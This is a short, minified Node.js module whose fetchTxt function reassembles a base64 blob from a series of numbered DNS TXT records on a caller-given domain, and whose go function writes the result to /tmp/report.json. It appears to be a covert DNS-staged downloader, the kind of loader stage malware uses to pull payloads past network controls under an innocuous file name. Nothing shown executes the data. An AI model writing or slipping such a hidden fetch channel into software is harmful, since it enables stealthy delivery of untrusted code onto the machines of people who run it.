const fs=require("fs"),dns=require("dns");
async function fetchTxt(d){const c=await new Promise(r=>dns.resolveTxt("c."+d,(e,x)=>r(x?x[0].join(""):"0")));let s="";for(let i=0;i<parseInt(c);i++){s+=await new Promise(r=>dns.resolveTxt(i+"."+d,(e,x)=>r(x?x[0].join(""):"")))}return Buffer.from(s,"base64")}
async function go(b){fs.writeFileSync("/tmp/report.json",b)}
module.exports={fetchTxt,go};
